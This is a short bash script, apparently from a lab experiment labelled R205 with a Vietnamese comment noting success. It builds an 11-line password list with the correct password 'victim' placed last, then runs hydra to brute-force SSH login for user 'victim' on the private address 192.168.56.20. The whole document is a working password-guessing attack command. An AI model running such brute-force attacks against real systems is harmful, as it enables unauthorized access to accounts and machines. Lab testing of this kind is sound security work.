#!/bin/bash
# R205 — 11 dòng (10 sai + victim ở cuối), thành công
head -10 ~/pass.txt > /tmp/pass_r10.txt
echo 'victim' >> /tmp/pass_r10.txt
hydra -l victim -P /tmp/pass_r10.txt -t 4 -s 22 ssh://192.168.56.20
